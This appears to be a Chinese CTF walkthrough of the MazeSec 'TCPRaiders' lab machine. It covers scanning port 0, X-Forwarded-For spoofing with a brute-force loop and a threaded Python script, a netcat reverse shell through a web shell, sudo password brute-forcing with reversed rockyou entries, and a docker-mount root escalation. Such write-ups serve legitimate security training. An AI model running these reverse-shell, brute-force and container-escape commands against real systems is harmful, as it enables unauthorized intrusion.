---
date: 2025-05-06T23:59:41+08:00
title : 'MazeSec-TCPRaiders'
categories:
  - Target Machine
tags:
  - mazesec
---

PS: 换了个 shell theme,真好看

```text
💠 dingtom@192.168.31.187 ~  [11:59:15]
$ nmap -p- 192.168.31.77 --min-rate 5000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-06 11:59 EDT
Nmap scan report for tcpraiders (192.168.31.77)
Host is up (0.00055s latency).
All 65535 scanned ports on tcpraiders (192.168.31.77) are in ignored states.
Not shown: 65535 closed tcp ports (reset)
MAC Address: 08:00:27:85:20:F8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 3.61 seconds
```

其实端口共有 65566 个，还有一个 0 端口

与大多数端口号不同，端口 0 是 TCP/IP 网络中的保留端口，这意味着不应在 TCP 或 UDP 消息中使用它。

但是这个端口跟其他端口一样有相应的 connect 功能

```text
ip        0        IP                # internet protocol, pseudo protocol number

💠 dingtom@192.168.31.187 ~  [11:59:24]
$ nmap -p 0 192.168.31.77 --min-rate 10000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-06 12:01 EDT
Nmap scan report for tcpraiders (192.168.31.77)
Host is up (0.00095s latency).

PORT  STATE SERVICE
0/tcp open  unknown
MAC Address: 08:00:27:85:20:F8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 0.24 seconds
```

经过群主的提示，这个应该用 nessus 扫也能扫出来

```text
$ nmap -sVC -O -p 0 192.168.31.77 --min-rate 10000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-06 12:03 EDT
WARNING: Service 192.168.31.77:0 had already soft-matched rtsp, but now soft-matched sip; ignoring second value
Nmap scan report for tcpraiders (192.168.31.77)
Host is up (0.00050s latency).

PORT  STATE SERVICE VERSION
0/tcp open  rtsp
|_rtsp-methods: ERROR: Script execution failed (use -d to debug)
| fingerprint-strings:
|   GetRequest, HTTPOptions:
|     HTTP/1.0 200 OK
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 3849
|     <!DOCTYPE html>
|     <html>
|     <head>
|     <meta charset="UTF-8">
|     <title>
|     flag
|     </title>
|     <style>
|     html, body {
|     margin: 0;
|     padding: 0;
|     overflow: hidden;
|     font-family: sans-serif;
|     text-align: center;
|     background: #f0f0f0;
|     color: #d43f57; margin-top: 20px; }
|     color: #d43f57; margin-top: 20px; }
|     .ad-banner {
|     margin: 10px auto;
|     font-size: 18px;
|     color: #555;
|     min-height: 1.5em;
|     opacity: 0;
|     transition: opacity 0.5s ease-in-out;
|     .fancy-text {
|     font-size: 22px;
|     font-weight: bold;
|     margin: 20px 0;
|_    animation: rotateScaleColor 1s infinite;
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port0-TCP:V=7.95%I=7%D=5/6%Time=681A32D3%P=x86_64-pc-linux-gnu%r(GetReq
SF:uest,F5A,"HTTP/1\.0\x20200\x20OK\r\nContent-Type:\x20text/html;\x20char
SF:set=utf-8\r\nContent-Length:\x203849\r\n\r\n<!DOCTYPE\x20html>\n<html>\
SF:n<head>\n\x20\x20\x20\x20<meta\x20charset=\"UTF-8\">\n\x20\x20\x20\x20<
...
SF:\x20rotateScaleColor\x201s\x20infinite;\n\x20\x20");
MAC Address: 08:00:27:85:20:F8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 5.X
OS CPE: cpe:/o:linux:linux_kernel:5
OS details: Linux 5.10 - 5.15
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.43 seconds

💠 dingtom@192.168.31.187 ~  [12:05:18]
$ curl ' http://192.168.31.77:0/'
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>邀请好友助力，赢 flag 大礼</title>
    <style>
...
    </style>
</head>
<body>
    <h1>HackMyVM 平台回馈老用户，好友助力赢大礼</h1>
    <p>活动真实有效，无需猜谜！只需要邀请足够多的好友为你助力，就可以轻松获得大礼包~</p>
    <div class="ad-banner" id="banner">XiaoYuEgA 上传了 WebShell</div>
    <div class="fancy-text">恭喜你，你今天超容易提权</div>

    <div class="progress-container">
        <div class="progress-bar">
            <div class="progress-fill"></div>
            <div class="progress-text">0%（0 / 65535）</div>
        </div>
    </div>
    <!-- Hey, don't forget to look for EASTER EGG! -->

    <p>你的助力链接<br>
        <code>http://192.168.31.77:0/support?token=799fde5f-7afa-4eff-b3ae-885c8de017fc</code>
    </p>
    <div class="fancy-text-sub-sub">这次你一定要获得 flag！</div>
    <div class="fancy-text-sub-sub">快去邀请好友助力吧~</div>

    <script>
        const messages = [
```

"ll104567 获得了 flag",

"XiaoYuEgA 上传了 WebShell",

"akaRed 获得了密码",

"ta0 成功提权",

"lzh 找到了漏洞",

"hyh 发现了后门",

"20206675 删库跑路了"

```text
        ];
        let index = 0;
        const banner = document.getElementById('banner');

        setInterval(() => {
            banner.style.opacity = 0;
            setTimeout(() => {
                index = (index + 1) % messages.length;
                banner.textContent = messages[index];
                banner.style.opacity = 1;
            }, 500);
        }, 1500);
    </script>
</body>
</html>

💠 dingtom@192.168.31.187 ~  [12:05:25]
$ curl 'http://192.168.31.77:0/support?token=799fde5f-7afa-4eff-b3ae-885c8de017fc'
```

助力成功~

```text
💠 dingtom@192.168.31.187 ~  [12:05:59]
$ curl 'http://192.168.31.77:0/support?token=799fde5f-7afa-4eff-b3ae-885c8de017fc'
```

你已经助力过了，下次再来吧~

```text
💠 dingtom@192.168.31.187 ~  [12:09:03]
$ curl ' http://192.168.31.77:0/support?token=799fde5f-7afa-4eff-b3ae-885c8de017fc' -H 'X-Forwarded-For:122.0.0.2'
```

助力成功~

这样就可以绕过了，而且好像只能这个参数，我尝试了很多

随手写个小脚本

```text
$ cat curl.sh
for i in $(seq 1 255):
do
        for j in $(seq 1 255):
        do
        curl ' http://192.168.31.77:0/support?token=799fde5f-7afa-4eff-b3ae-885c8de017fc' -H "X-Forwarded-For:$i.$j.0.2"
        done
done
```

之后让 ai 写了个高并发

```text
curl.py
import requests
from concurrent.futures import ThreadPoolExecutor
import socket
```

url = 'http://192.168.31.77:0/support?token=799fde5f-7afa-4eff-b3ae-885c8de017fc'  # 修正端口号

```text
def connect_to_port_zero(host, path, headers):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)

        # 连接到端口0
        s.connect((host, 0))

        # 构建HTTP请求
        request = f"GET {path} HTTP/1.1\r\n"
        request += f"Host: {host}\r\n"

        for key, value in headers.items():
            request += f"{key}: {value}\r\n"
```

request += "\r\n"  # 请求结束

```text
        # 发送请求
        s.sendall(request.encode())

        # 接收响应
        response = b""
        while True:
            data = s.recv(4096)
            if not data:
                break
            response += data

        s.close()
        return response.decode('utf-8', errors='ignore')
    except Exception as e:
```

return f"连接失败: {str(e)}"

```text
def task(n):
    for i in range(0, 256):
        for j in range(0, 256):
            try:
                host = f'{i}.{j}.0.2'
                target_host = '192.168.31.77'
                path = '/support?token=799fde5f-7afa-4eff-b3ae-885c8de017fc'

                headers = {
                    'X-Forwarded-For': host,
                    'User-Agent': 'Mozilla/5.0'
                }

                response = connect_to_port_zero(target_host, path, headers)
```

print(f"IP {host} 响应: {response[:100]}...")

```text
            except Exception as e:
```

print(f"请求 {host} 失败: {str(e)}")

```text
if __name__ == '__main__':
    with ThreadPoolExecutor(max_workers=500) as executor:
        futures = [executor.submit(task, i) for i in range(5)]
        for future in futures:
            future.result()

$ curl 'http://192.168.31.77:0/'

            <html>
            <head>
...
            </head>
            <body>
                <h2>WebShell</h2>
                <form method="POST">
                    <input type="text" name="cmd" placeholder="Enter command" autofocus />
                    <button type="submit">Run</button>
                </form>
                <pre></pre>
            </body>
            </html>

💠 dingtom@192.168.31.187 ~  [3:44:11]
$ curl 'http://192.168.31.77:0/' -X POST -d 'cmd=busybox+nc+192.168.31.187+1234+-e+/bin/ash'

💠 dingtom@192.168.31.187 ~  [3:46:38]
$ nc -lvnp 1234
python -c 'import pty; pty.spawn("/bin/ash")'

/opt/web $ id
uid=1000(runner) gid=1000(runner) groups=1000(runner)

/ $ cat /etc/passwd | grep sh
root:x:0:0:root:/root:/bin/sh
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
runner:x:1000:1000:::/bin/sh
luna:x:1001:1001::/home/luna:/bin/sh

/ $ sudo -l
Matching Defaults entries for runner on tcpraiders:

    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for runner:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User runner may run the following commands on tcpraiders:
    (luna) NOPASSWD: /usr/sbin/luna

/ $ sudo -u luna /usr/sbin/luna
.yranoitcid eht ni semit 511 dnuof neeb sah tI .kaew oot si drowssap ruoY :TRELA
 drowssaP: cccc
.drowssap tcerrocnI

$ cat note| rev
ALERT: Your password is too weak. It has been found 115 times in the dictionary.
cccc :Password
Incorrect password.

$ head -n 50000 /usr/share/wordlists/rockyou.txt > rockyou50000

/opt/web $ for pass in $(cat rockyou50000); do echo "[*]Now:$pass" && echo -n "$
pass" | sudo -S -u luna /usr/sbin/luna; done > su.log
```

这里我用正的密码无法破解

```text
/opt/web $ for pass in $(cat rockyou50000); do echo "[*]Now:$pass" && echo -n "$
pass" | rev | sudo -S -u luna /usr/sbin/luna; done > su.log

/opt/web $ cat su.log | grep drowssaP | grep Now
 drowssaP: [*]Now:maryjane420
```

应该就是上面的那个密码

```text
/opt/web $ cat su.log | grep maryjane420 -C 3
 drowssaP: .drowssap tcerrocnI
[*]Now:maybe
.yranoitcid eht ni semit 511 dnuof neeb sah tI .kaew oot si drowssap ruoY :TRELA
 drowssaP: [*]Now:maryjane420
.yranoitcid eht ni semit 511 dnuof neeb sah tI .kaew oot si drowssap ruoY :TRELA
 drowssaP: .drowssap tcerrocnI
[*]Now:marleni

/opt/web $ sudo -u luna /usr/sbin/luna
.yranoitcid eht ni semit 511 dnuof neeb sah tI .kaew oot si drowssap ruoY :TRELA
 drowssaP: ebyam
/opt/web $ id
uid=1001(luna) gid=1001(luna) groups=1001(luna)

~ $ cat user.flag
flag{1b925e677f649ce856f61e3846466252e75cc179}

~ $ sudo -l
Matching Defaults entries for luna on tcpraiders:

    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for luna:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User luna may run the following commands on tcpraiders:
    (ALL) NOPASSWD: /usr/bin/docker build *, /usr/bin/docker run *

~ $ sudo docker run -v /:/mnt --rm -it ghcr.io/linuxcontainers/alpine chroot /mnt sh
/ # id
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)

~ # cat root.flag
flag{641d35852cd6fdaab8a6a621d40c3d5ac2b453aa}
```
